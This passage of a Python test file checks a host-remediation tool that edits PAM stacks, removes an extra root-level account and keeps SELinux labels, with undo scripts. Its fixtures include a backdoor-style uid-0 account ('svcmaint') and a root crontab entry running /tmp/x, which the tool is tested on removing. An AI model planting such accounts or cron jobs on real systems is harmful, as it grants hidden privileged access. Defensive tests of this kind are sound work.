        """An optional module never decides a stack that has another that does; a required or sufficient
        one may be the account check itself: by hand."""
        optional = b"@include common-auth\n@include common-account\naccount optional pam_tacplus.so server=x\n"
        files = {**TestRoundFive.BASE, "/etc/pam.d/sshd": optional}
        assert list(linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_tacplus.so", PLAN)) == [
            "/etc/pam.d/sshd"
        ]
        required = {**files, "/etc/pam.d/sshd": optional.replace(b"optional", b"required")}
        assert linux_edits.pam(required, "/lib/x86_64-linux-gnu/security/pam_tacplus.so", PLAN) is None

    def test_a_line_of_no_known_type_is_an_auth_line_only_and_sssd_never_stands_in(self):
        typo = b"@include common-auth\naccount optional pam_vendor.so\nsesion required pam_limits.so\n"
        files = {**TestRoundFive.BASE, "/etc/pam.d/sshd": typo}
        assert linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN) is None, (
            "libpam keeps the typo line with auth: the account stack passed before, and would not after"
        )
        sss = (b"@include common-auth\naccount optional pam_vendor.so\n"
               b"account [default=bad success=ok user_unknown=ignore] pam_sss.so\n")  # fmt: skip
        assert (
            linux_edits.pam({**files, "/etc/pam.d/sshd": sss}, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN)
            is None
        )


class TestRoundEight:
    def test_a_stack_whose_only_success_was_the_removed_module_is_kept(self):
        """pam_motd ignores: with the removed module gone, sshd's session stack would open for no one."""
        sshd = b"@include common-auth\n@include common-account\nsession optional pam_vendor.so\nsession optional pam_motd.so motd=/run/motd.dynamic\n"
        files = {**TestRoundFive.BASE, "/etc/pam.d/sshd": sshd}
        assert linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN) is None
        beside = {**files, "/etc/pam.d/sshd": sshd + b"@include common-session\n"}
        assert list(linux_edits.pam(beside, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN)) == [
            "/etc/pam.d/sshd"
        ]

    def test_sssd_never_stands_in_for_a_local_account_in_a_changed_stack(self):
        sshd = (b"@include common-auth\n@include common-account\nsession optional pam_vendor.so\nsession optional pam_sss.so\n"
                b"session optional pam_motd.so motd=/run/motd.dynamic\n")  # fmt: skip
        files = {**TestRoundFive.BASE, "/etc/pam.d/sshd": sshd}
        assert linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN) is None


def _account_files(tmp_path: Path) -> tuple[Path, Path]:
    passwd, shadow = tmp_path / "passwd", tmp_path / "shadow"
    passwd.write_text("root:x:0:0:root:/root:/bin/bash\nsvcmaint:x:0:0::/root:/bin/bash\n"
                      "alice:x:1000:1000::/home/alice:/bin/bash\n")  # fmt: skip
    shadow.write_text("root:$6$r:19000:0:99999:7:::\nsvcmaint:$6$s:19000:0:99999:7:::\nalice:$6$a:19000:0:99999:7:::\n")
    passwd.chmod(0o644)
    shadow.chmod(0o640)
    return passwd, shadow


def _uid0_scripts(tmp_path: Path, passwd: Path, shadow: Path, plan: str = "plan-u") -> tuple[str, str]:
    fix, undo = scripts(plan, "h1", [{"op": "remove_uid0", "account": "svcmaint"}], folder_root=str(tmp_path / "q"))
    return tuple(s.replace("/etc/passwd", str(passwd)).replace("/etc/shadow", str(shadow)) for s in (fix, undo))


def test_an_extra_user_id_0_account_is_removed_and_the_undo_puts_it_back(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    before = passwd.read_text(), shadow.read_text()
    fix, undo = _uid0_scripts(tmp_path, passwd, shadow)
    ran = _run(fix, tmp_path)
    assert ran.returncode == 0 and "posture: 1 done svcmaint" in ran.stdout, ran.stdout + ran.stderr
    assert "svcmaint" not in passwd.read_text() and "svcmaint" not in shadow.read_text()
    assert "alice:x:1000" in passwd.read_text() and "root:$6$r" in shadow.read_text()
    assert oct(passwd.stat().st_mode & 0o777) == "0o644" and oct(shadow.stat().st_mode & 0o777) == "0o640"
    ran = _run(undo, tmp_path, rooted=True)
    assert ran.returncode == 0 and "posture: 1 done svcmaint" in ran.stdout, ran.stdout + ran.stderr
    assert sorted(passwd.read_text().splitlines()) == sorted(before[0].splitlines())
    assert sorted(shadow.read_text().splitlines()) == sorted(before[1].splitlines())
    assert oct(shadow.stat().st_mode & 0o777) == "0o640"
    again = _run(undo, tmp_path, rooted=True)
    assert "skipped" in again.stdout and passwd.read_text().count("svcmaint:") == 1


def test_an_account_no_longer_user_id_0_is_left_alone(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    passwd.write_text(passwd.read_text().replace("svcmaint:x:0:0", "svcmaint:x:1001:1001"))
    before = passwd.read_text(), shadow.read_text()
    fix, _ = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-w")
    ran = _run(fix, tmp_path)
    assert "posture: 1 skipped svcmaint is not an extra user id 0 account now" in ran.stdout
    assert (passwd.read_text(), shadow.read_text()) == before


CHMOD_FAILS_ON_THE_SECOND_FILE = '#!/bin/sh\ncase "$*" in *"/shadow"*) exit 1 ;; esac\nexec chmod.real "$@"\n'


def _failing_chmod(tmp_path: Path) -> str:
    """A chmod that refuses the second password file (as `chattr +i` or a full disk would)."""
    real = shutil.which("chmod")
    return CHMOD_FAILS_ON_THE_SECOND_FILE.replace("chmod.real", real)


def test_rewritten_password_files_keep_their_selinux_label(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    fix, undo = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-l")
    selinux = {k: SELINUX_ON[k] for k in ("selinuxenabled", "chcon")}
    assert _run(fix, tmp_path, **selinux).returncode == 0
    assert _run(undo, tmp_path, rooted=True, **selinux).returncode == 0
    labels = [line for line in (tmp_path / "tools.log").read_text().splitlines() if line.startswith("chcon")]
    assert [line.split()[1] for line in labels] == [f"--reference={passwd}", f"--reference={shadow}"] * 2
    assert all(line.split()[-1].startswith(f"{tmp_path}/q/") for line in labels), "labelled before the move"


def test_a_name_on_more_than_one_password_line_is_left_to_a_person(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    passwd.write_text(passwd.read_text() + "svcmaint:x:1002:1002::/home/svcmaint:/bin/sh\n")
    before = passwd.read_text(), shadow.read_text()
    fix, _ = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-d")
    ran = _run(fix, tmp_path)
    assert "posture: 1 skipped svcmaint is on more than one line of" in ran.stdout
    assert (passwd.read_text(), shadow.read_text()) == before


def test_a_fix_that_stops_after_the_first_file_is_still_undone(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    before = passwd.read_text(), shadow.read_text()
    fix, undo = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-h")
    ran = _run(fix, tmp_path, chmod=_failing_chmod(tmp_path))
    assert "posture: 1 failed svcmaint" in ran.stdout and "svcmaint" not in passwd.read_text()
    ran = _run(undo, tmp_path, rooted=True)
    assert "posture: 1 done svcmaint" in ran.stdout, ran.stdout + ran.stderr
    assert sorted(passwd.read_text().splitlines()) == sorted(before[0].splitlines())
    assert sorted(shadow.read_text().splitlines()) == sorted(before[1].splitlines())


def test_an_undo_that_stops_after_the_first_file_finishes_when_run_again(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    before = passwd.read_text(), shadow.read_text()
    fix, undo = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-i")
    assert "posture: 1 done svcmaint" in _run(fix, tmp_path).stdout
    half = _run(undo, tmp_path, rooted=True, chmod=_failing_chmod(tmp_path))
    assert "posture: 1 failed svcmaint" in half.stdout and "svcmaint" in passwd.read_text()
    (tmp_path / "stubs" / "chmod").unlink()  # the cause is gone (the sandbox keeps its tools between runs)
    again = _run(undo, tmp_path, rooted=True)
    assert "posture: 1 done svcmaint" in again.stdout, again.stdout + again.stderr
    assert sorted(passwd.read_text().splitlines()) == sorted(before[0].splitlines())
    assert sorted(shadow.read_text().splitlines()) == sorted(before[1].splitlines())


# chcon refuses unless the new file is still in quarantine: the label must be set before the move
SELINUX_ON = {"selinuxenabled": "#!/bin/sh\nexit 0\n",
              "chcon": '#!/bin/sh\necho "chcon $*" >> "$LOG"\neval f=\\${$#}\n[ -e "$f" ] || exit 1\n',
              "restorecon": '#!/bin/sh\necho "restorecon $*" >> "$LOG"\n'}  # fmt: skip


def _label_calls(tmp_path: Path) -> list[str]:
    log = tmp_path / "tools.log"
    return (
        [line for line in log.read_text().splitlines() if line.startswith(("chcon", "restorecon"))]
        if log.exists()
        else []
    )


def test_an_edited_file_and_its_undo_keep_the_file_s_selinux_label(tmp_path):
    crontab = tmp_path / "crontab"
    crontab.write_text("* * * * * root /tmp/x\n")
    new = b"# off\n"
    step = _file_step("edit", crontab, check="none", new_sha256=hashlib.sha256(new).hexdigest(),
                      new_base64=base64.b64encode(new).decode())  # fmt: skip
    fix, undo = scripts("plan-s", "h1", [step], folder_root=str(tmp_path / "q"))
    assert _run(fix, tmp_path, **SELINUX_ON).returncode == 0 and crontab.read_bytes() == new
    assert _label_calls(tmp_path) == [f"chcon --reference={crontab} -- {tmp_path}/q/plan-s/1.new"]
    (tmp_path / "tools.log").unlink()
    assert _run(undo, tmp_path, rooted=True, **SELINUX_ON).returncode == 0
    assert crontab.read_text() == "* * * * * root /tmp/x\n"
    assert _label_calls(tmp_path) == [f"chcon --reference={crontab} -- {tmp_path}/q/plan-s/1.back"]


def test_a_file_put_where_none_is_gets_the_policy_s_label(tmp_path):
    from src.posture.remediation.host_fix_script import COMMON

    new, target = tmp_path / "new", tmp_path / "etc-file"
    new.write_text("x\n")
    ran = _run(
        COMMON.format(folder=str(tmp_path / "q")) + f"put {new} {target} && echo placed\n", tmp_path, **SELINUX_ON
    )
    assert "placed" in ran.stdout and target.read_text() == "x\n", ran.stdout + ran.stderr
    assert _label_calls(tmp_path) == [f"restorecon -- {target}"]


def test_without_selinux_no_label_tool_runs(tmp_path):
    crontab = tmp_path / "crontab"
    crontab.write_text("x\n")
    new = b"# off\n"
    step = _file_step("edit", crontab, check="none", new_sha256=hashlib.sha256(new).hexdigest(),
                      new_base64=base64.b64encode(new).decode())  # fmt: skip
    fix, _ = scripts("plan-t", "h1", [step], folder_root=str(tmp_path / "q"))
    off = {**SELINUX_ON, "selinuxenabled": "#!/bin/sh\nexit 1\n"}
    assert _run(fix, tmp_path, **off).returncode == 0 and crontab.read_bytes() == new
    assert _label_calls(tmp_path) == []


def test_a_label_that_cannot_be_set_leaves_the_file_as_it_was(tmp_path):
    crontab = tmp_path / "crontab"
    crontab.write_text("* * * * * root /tmp/x\n")
    new = b"# off\n"
    step = _file_step("edit", crontab, check="none", new_sha256=hashlib.sha256(new).hexdigest(),
                      new_base64=base64.b64encode(new).decode())  # fmt: skip
    fix, undo = scripts("plan-f", "h1", [step], folder_root=str(tmp_path / "q"))
    refused = {**SELINUX_ON, "chcon": "#!/bin/sh\nexit 1\n"}
    ran = _run(fix, tmp_path, **refused)
    assert ran.returncode != 0 and f"posture: 1 failed {crontab}" in ran.stdout, ran.stdout + ran.stderr
    assert crontab.read_text() == "* * * * * root /tmp/x\n"
    assert not (tmp_path / "q" / "plan-f" / "done").exists()
    assert "the fix did not change" in _run(undo, tmp_path, rooted=True).stdout
